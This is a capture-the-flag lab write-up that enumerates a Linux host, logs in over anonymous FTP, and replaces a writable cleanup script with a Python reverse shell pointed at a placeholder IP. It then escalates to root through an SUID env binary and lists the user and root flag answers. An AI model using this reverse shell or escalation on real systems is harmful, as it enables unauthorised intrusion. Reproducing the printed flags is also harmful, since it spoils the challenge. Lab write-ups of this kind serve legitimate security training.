
Got the target ip : 10.49.175.24

Lets start by running a nmap scan 

```
nmap 10.49.175.24 -sV -v                
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-23 20:07 +0530  
NSE: Loaded 48 scripts for scanning.  
Initiating Ping Scan at 20:07  
Scanning 10.49.175.24 [4 ports]  
Completed Ping Scan at 20:07, 0.03s elapsed (1 total hosts)  
Initiating Parallel DNS resolution of 1 host. at 20:07  
Completed Parallel DNS resolution of 1 host. at 20:07, 0.50s elapsed  
Initiating SYN Stealth Scan at 20:07  
Scanning 10.49.175.24 [1000 ports]  
Discovered open port 445/tcp on 10.49.175.24  
Discovered open port 21/tcp on 10.49.175.24  
Discovered open port 139/tcp on 10.49.175.24  
Discovered open port 22/tcp on 10.49.175.24  
Completed SYN Stealth Scan at 20:07, 0.22s elapsed (1000 total ports)  
Initiating Service scan at 20:07  
Scanning 4 services on 10.49.175.24  
Completed Service scan at 20:07, 11.92s elapsed (4 services on 1 host)  
NSE: Script scanning 10.49.175.24.  
Initiating NSE at 20:07  
Completed NSE at 20:07, 0.01s elapsed  
Initiating NSE at 20:07  
Completed NSE at 20:07, 0.00s elapsed  
Nmap scan report for 10.49.175.24  
Host is up (0.0070s latency).  
Not shown: 996 closed tcp ports (reset)  
PORT    STATE SERVICE     VERSION  
21/tcp  open  ftp         vsftpd 2.0.8 or later  
22/tcp  open  ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)  
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)  
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)  
Service Info: Host: ANONYMOUS; OS: Linux; CPE: cpe:/o:linux:linux_kernel  
  
Read data files from: /usr/share/nmap  
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .  
Nmap done: 1 IP address (1 host up) scanned in 12.98 seconds  
          Raw packets sent: 1004 (44.152KB) | Rcvd: 1001 (40.056KB)
```

This result answers first 3 questions 

Question 1 : 
Enumerate the machine.  How many ports are open?
Answer : 4

Question 2 :
What service is running on port 21?
Answer : ftp

Question 3 :
What service is running on ports 139 and 445?
Answer : smb

Lets try connecting to the ftp server 

```
ftp 10.49.175.24  
Connected to 10.49.175.24.  
220 NamelessOne's FTP Server!  
Name (10.49.175.24:avaneesh): anonymous  
331 Please specify the password.  
Password:    
230 Login successful.  
Remote system type is UNIX.  
Using binary mode to transfer files.
```

Login creds :
username : anonymous
password : admin

Lets look around for files

```
ftp> ls  
229 Entering Extended Passive Mode (|||20427|)  
150 Here comes the directory listing.  
drwxrwxrwx    2 111      113          4096 Jun 04  2020 scripts
```

```
ftp> cd scripts  
250 Directory successfully changed.  
ftp> ls  
229 Entering Extended Passive Mode (|||64989|)  
150 Here comes the directory listing.  
-rwxr-xrwx    1 1000     1000          314 Jun 04  2020 clean.sh  
-rw-rw-r--    1 1000     1000         1333 Jun 23 14:47 removed_files.log  
-rw-r--r--    1 1000     1000           68 May 12  2020 to_do.txt  
226 Directory send OK.
```

clean.sh caught my attention 

Lets download it to our local machine 

```
ftp> get clean.sh  
local: clean.sh remote: clean.sh  
229 Entering Extended Passive Mode (|||7781|)  
150 Opening BINARY mode data connection for clean.sh (314 bytes).  
100% |************************************************************************************************************************************************************************************************|   314        3.79 MiB/s    00:00 ETA  
226 Transfer complete.  
314 bytes received in 00:00 (57.47 KiB/s)
```

Basically clean.sh is a script which is used to clear the /tmp folder 

```
#!/bin/bash  
  
tmp_files=0  
echo $tmp_files  
if [ $tmp_files=0 ]  
then  
       echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log  
else  
   for LINE in $tmp_files; do  
       rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log;done
```

Lets upload clean.sh after making it a reverse shell

```
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("your_ip",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Open a terminal and set up a listener on port 1234 

```
nc -lnvp 1234
```

Now upload the new clean.sh on the ftp server using the put command

We get a shell 

Exploring the shell there are two files 

pics and user.txt

Therefore,
Question 4
There's a share on the user's computer.  What's it called?
Answer:
pics

Question 5
user.txt
Answer:
90d6f992585815ff991e68748c414740

Now lets do root privilege escalation 

First, locate linpeas.sh in your machine then upload it to the anonymous machine. Immediately after running, it lit up after detecting env has a SUID bit set. Which we may use to escalate our privilege in the machine.
We get 
/usr/bin/env 

Looked up for an exploit regarding this 

Got it 

```
env /bin/sh -p
```

Before executing this make sure you are in the /tmp folder

We get root access after executing it

lets get root.txt

```
cat /root/root.txt
```

Therefore, 
Question 6
root.txt
Answer:
4d930091c31a622a7ed10f27999af363